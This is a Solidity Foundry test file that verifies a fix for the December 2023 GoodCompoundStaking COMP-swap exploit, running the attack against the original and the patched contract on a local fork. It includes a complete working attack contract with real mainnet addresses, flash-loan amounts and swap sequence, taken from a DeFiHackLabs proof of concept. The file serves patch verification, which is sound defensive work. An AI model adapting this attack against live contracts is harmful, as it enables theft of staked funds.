// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the GoodDollar GoodCompoundStaking (Dec 2023) COMP-swap exploit.
//
// The fix (patch/fix.diff): GoodCompoundStakingV2.redeemUnderlyingToDAI() no longer sells
// the staking contract's COMP with `_minTokenReturn = 0`. It passes
// `_minDAIForComp(amount)`: the COMP's value at Compound's COMP/USD oracle price
// (Comptroller.oracle().getUnderlyingPrice(cCOMP)) less 5%. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with the
// on-chain implementation's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-12-GoodCompound_exp --match-path test/GoodCompound_patch.sol -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
    function withdraw(uint256) external;
}

interface IBalancerVaultLike {
    function flashLoan(address recipient, address[] memory tokens, uint256[] memory amounts, bytes memory userData)
        external;
}

interface IUniV2PairLike {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

interface IUniV2RouterLike {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
    function getAmountsOut(uint256 amountIn, address[] calldata path) external view returns (uint256[] memory);
}

interface IComptrollerLike {
    function enterMarkets(address[] memory) external;
    function claimComp(address, address[] memory) external;
    function oracle() external view returns (address);
}

interface IPriceOracleLike {
    function getUnderlyingPrice(address cToken) external view returns (uint256);
}

interface ICompoundTokenLike {
    function borrow(uint256) external;
    function repayBorrow(uint256) external;
    function redeem(uint256) external;
}

interface IGoodFundManagerLike {
    function collectInterest(address[] memory, bool) external;
}

address constant BALANCER = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
address constant COMP = 0xc00e94Cb662C3520282E6f5717214004A7f26888;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant DAI = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
address constant CETH = 0x4Ddc2D193948926D02f9B1fE9e1daa0718270ED5;
address constant CCOMP = 0x70e36f6BF80a52b3B46b3aF8e106CC0ed743E8e4;
address constant CDAI = 0x5d3a536E4D6DbD6114cc1Ead35777bAB948E3643;
address constant COMPTROLLER = 0x3d9819210A31b4961b30EF54bE2aeD79B9c9Cd3B;
address constant SUSHI_PAIR = 0x31503dcb60119A812feE820bb7042752019F2355;
address constant UNI_PAIR = 0xCFfDdeD873554F362Ac02f8Fb1f02E5ada10516f; // COMP/WETH, token0 = COMP
address constant ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;
address constant STAKING = 0x7b7246C78e2F900D17646FF0CB2EC47D6BA10754; // GoodCompoundStakingV2 proxy
address constant STAKING_IMPL = 0x15759Ab2FA2195135BD9d9BFd85E39A8F8F8423C; // the vulnerable implementation
address constant FUND_MANAGER = 0x0c6C80D2061afA35E160F3799411d83BDEEA0a5A;
address constant PROFIT_RECEIVER = 0xa8Ca14Af6ef32A1Be44652CA13d0071bf855f8DD;

/// The DeFiHackLabs attack from test/GoodCompound_exp.sol (testExploit / receiveFlashLoan /
/// uniswapV2Call, same calls and amounts), moved into its own contract so it can run against
/// both versions.
contract GoodCompoundAttacker {
    function attack() external {
        address[] memory tokens = new address[](2);
        tokens[0] = COMP;
        tokens[1] = WETH;
        uint256[] memory amounts = new uint256[](2);
        amounts[0] = 894_410_483_325_707_881_040;
        amounts[1] = 55_693_783_410_001_174_957_472;
        IBalancerVaultLike(BALANCER).flashLoan(address(this), tokens, amounts, "");
    }

    function receiveFlashLoan(address[] memory, uint256[] memory amounts, uint256[] memory, bytes calldata)
        external
    {
        IERC20Like(WETH).withdraw(amounts[1]);
        (bool ok1,) = CETH.call{value: 450}(abi.encodeWithSignature("mint()"));
        require(ok1, "Call failed");

        address[] memory markets = new address[](1);
        markets[0] = CETH;
        IComptrollerLike(COMPTROLLER).enterMarkets(markets);
        ICompoundTokenLike(CCOMP).borrow(14_995_000_000_000_000_000_000);
        // double flashloan
        IUniV2PairLike(SUSHI_PAIR).swap(4_200_000_000_000_000_000_000, 0, address(this), "0x30");

        IERC20Like(COMP).approve(CCOMP, type(uint256).max);
        ICompoundTokenLike(CCOMP).repayBorrow(14_995_000_000_000_000_000_000);
        ICompoundTokenLike(CETH).redeem(IERC20Like(CETH).balanceOf(address(this)));
        (bool ok2,) = WETH.call{value: 450 ether}(abi.encodeWithSignature("deposit()"));
        require(ok2, "Call failed");

        IERC20Like(WETH).transfer(BALANCER, 55_693_783_410_001_174_957_472);
        IERC20Like(COMP).transfer(BALANCER, 894_410_483_325_707_881_040);
        IERC20Like(COMP).transfer(PROFIT_RECEIVER, IERC20Like(COMP).balanceOf(address(this)));
    }

    function uniswapV2Call(address, uint256, uint256, bytes calldata) external {
        IERC20Like(COMP).approve(ROUTER, type(uint256).max);
        IERC20Like(WETH).approve(ROUTER, type(uint256).max);

        IERC20Like(COMP).transferFrom(PROFIT_RECEIVER, address(this), 7_400_000_000_000_000_000);
        uint256 compBalance = IERC20Like(COMP).balanceOf(address(this));

        address[] memory path = new address[](2);
        path[0] = COMP;
        path[1] = WETH;
        IUniV2RouterLike(ROUTER).swapExactTokensForTokens(compBalance, 1, path, address(this), block.timestamp << 1);

        address[] memory path2 = new address[](1);
        path2[0] = CDAI;
        IComptrollerLike(COMPTROLLER).claimComp(STAKING, path2);

        address[] memory targets = new address[](5);
        for (uint256 i; i < 5; i++) {
            targets[i] = STAKING;
        }
        IGoodFundManagerLike(FUND_MANAGER).collectInterest(targets, true);
        uint256 wethBalance = IERC20Like(WETH).balanceOf(address(this));

        address[] memory path3 = new address[](2);
        path3[0] = WETH;
        path3[1] = COMP;
        IUniV2RouterLike(ROUTER).swapExactTokensForTokens(wethBalance, 1, path3, address(this), block.timestamp << 1);

        IERC20Like(COMP).transfer(SUSHI_PAIR, 4_206_320_627_691_200_181_954);
        (bool ok,) = WETH.call{value: 55_244 ether}(abi.encodeWithSignature("deposit()"));
        require(ok, "Call failed");
        IERC20Like(WETH).transfer(SUSHI_PAIR, 149_285_130_679_667_947);
    }

    receive() external payable {}
}

contract GoodCompoundPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x15759ab2fa2195135bd9d9bfd85e39a8f8f8423c.hex";

    // GoodCompoundStakingV2's InterestCollected(recipient, iTokenGains, tokenGains,
    // actualTokenRedeemed, actualRewardTokenEarned, interestCollectedInDAI)
    bytes32 constant INTEREST_COLLECTED =
        keccak256("InterestCollected(address,uint256,uint256,uint256,uint256,uint256)");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_759_541 - 1);
        vm.label(STAKING, "GoodCompoundStakingV2");
        vm.label(UNI_PAIR, "UniV2 COMP/WETH");
    }

    function _applyPatch() internal {
        vm.etch(STAKING_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same setup as the PoC's setUp(): a cETH balance snapshot on the attack contract and
    /// profit_receiver's COMP approval.
    function _deployAttacker() internal returns (GoodCompoundAttacker attacker) {
        attacker = new GoodCompoundAttacker();
        deal(CETH, address(attacker), 2_240_854_452_867);
        vm.prank(PROFIT_RECEIVER);
        IERC20Like(COMP).approve(address(attacker), type(uint256).max);
    }

    /// Control: on the original code the attack nets ~250.63 COMP.
    function test_vulnerable_exploitStealsComp() public {
        GoodCompoundAttacker attacker = _deployAttacker();
        uint256 before = IERC20Like(COMP).balanceOf(PROFIT_RECEIVER);
        attacker.attack();
        uint256 profit = IERC20Like(COMP).balanceOf(PROFIT_RECEIVER) - before;
        emit log_named_decimal_uint("vulnerable: attacker COMP profit", profit, 18);
        assertGt(profit, 250 ether, "vulnerable staking contract should be drained");
    }

    /// Patched: the first slippage-free COMP dump now demands the oracle value and reverts;
    /// the whole flash-loan transaction unwinds.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        GoodCompoundAttacker attacker = _deployAttacker();
        uint256 receiverBefore = IERC20Like(COMP).balanceOf(PROFIT_RECEIVER);
        uint256 stakingCompBefore = IERC20Like(COMP).balanceOf(STAKING);
        (uint112 r0, uint112 r1,) = IUniV2PairLike(UNI_PAIR).getReserves();

        vm.expectRevert(bytes("UniswapV2Router: INSUFFICIENT_OUTPUT_AMOUNT"));
        attacker.attack();

        (uint112 r0After, uint112 r1After,) = IUniV2PairLike(UNI_PAIR).getReserves();
        emit log_named_decimal_uint("patched: attacker COMP", IERC20Like(COMP).balanceOf(PROFIT_RECEIVER), 18);
        assertEq(IERC20Like(COMP).balanceOf(PROFIT_RECEIVER), receiverBefore, "attacker gains nothing");
        assertEq(IERC20Like(COMP).balanceOf(STAKING), stakingCompBefore, "staking COMP not sold");
        assertEq(r0After, r0, "pool COMP reserve unchanged");
        assertEq(r1After, r1, "pool WETH reserve unchanged");
    }

    /// The patch keeps the harvest working: at the honest pool price an ordinary
    /// collectInterest() still sells the COMP rewards for DAI, above the oracle-based minimum.
    function test_patched_honestHarvestStillSellsComp() public {
        _applyPatch();
        address[] memory markets = new address[](1);
        markets[0] = CDAI;
        IComptrollerLike(COMPTROLLER).claimComp(STAKING, markets); // accrue the real COMP rewards
        uint256 stakingComp = IERC20Like(COMP).balanceOf(STAKING);
        assertGt(stakingComp, 0, "staking holds COMP rewards");

        uint256 compPrice = IPriceOracleLike(IComptrollerLike(COMPTROLLER).oracle()).getUnderlyingPrice(CCOMP);
        emit log_named_decimal_uint("oracle COMP price (USD)", compPrice, 18);

        address[] memory targets = new address[](1);
        targets[0] = STAKING;
        vm.recordLogs();
        vm.prank(makeAddr("keeper"));
        IGoodFundManagerLike(FUND_MANAGER).collectInterest(targets, true);

        uint256 compSold;
        uint256 daiOut;
        Vm.Log[] memory logs = vm.getRecordedLogs();
        for (uint256 i; i < logs.length; i++) {
            if (logs[i].emitter == STAKING && logs[i].topics[0] == INTEREST_COLLECTED) {
                (,,, uint256 tokenRedeemed, uint256 rewardSold, uint256 totalDai) =
                    abi.decode(logs[i].data, (address, uint256, uint256, uint256, uint256, uint256));
                compSold = rewardSold;
                // for cDAI, interestCollectedInDAI = cDAI interest (in DAI) + DAI from the COMP swap
                daiOut = totalDai - tokenRedeemed;
            }
        }
        assertGt(compSold, 0, "COMP rewards were sold");
        assertEq(IERC20Like(COMP).balanceOf(STAKING), stakingComp - compSold, "sold COMP left the contract");

        uint256 minDai = (compSold * compPrice * 95) / (100 * 1e18);
        emit log_named_decimal_uint("honest harvest: COMP sold", compSold, 18);
        emit log_named_decimal_uint("honest harvest: DAI received", daiOut, 18);
        emit log_named_decimal_uint("honest harvest: oracle minimum DAI", minDai, 18);
        assertGe(daiOut, minDai, "honest swap clears the oracle minimum");
    }
}
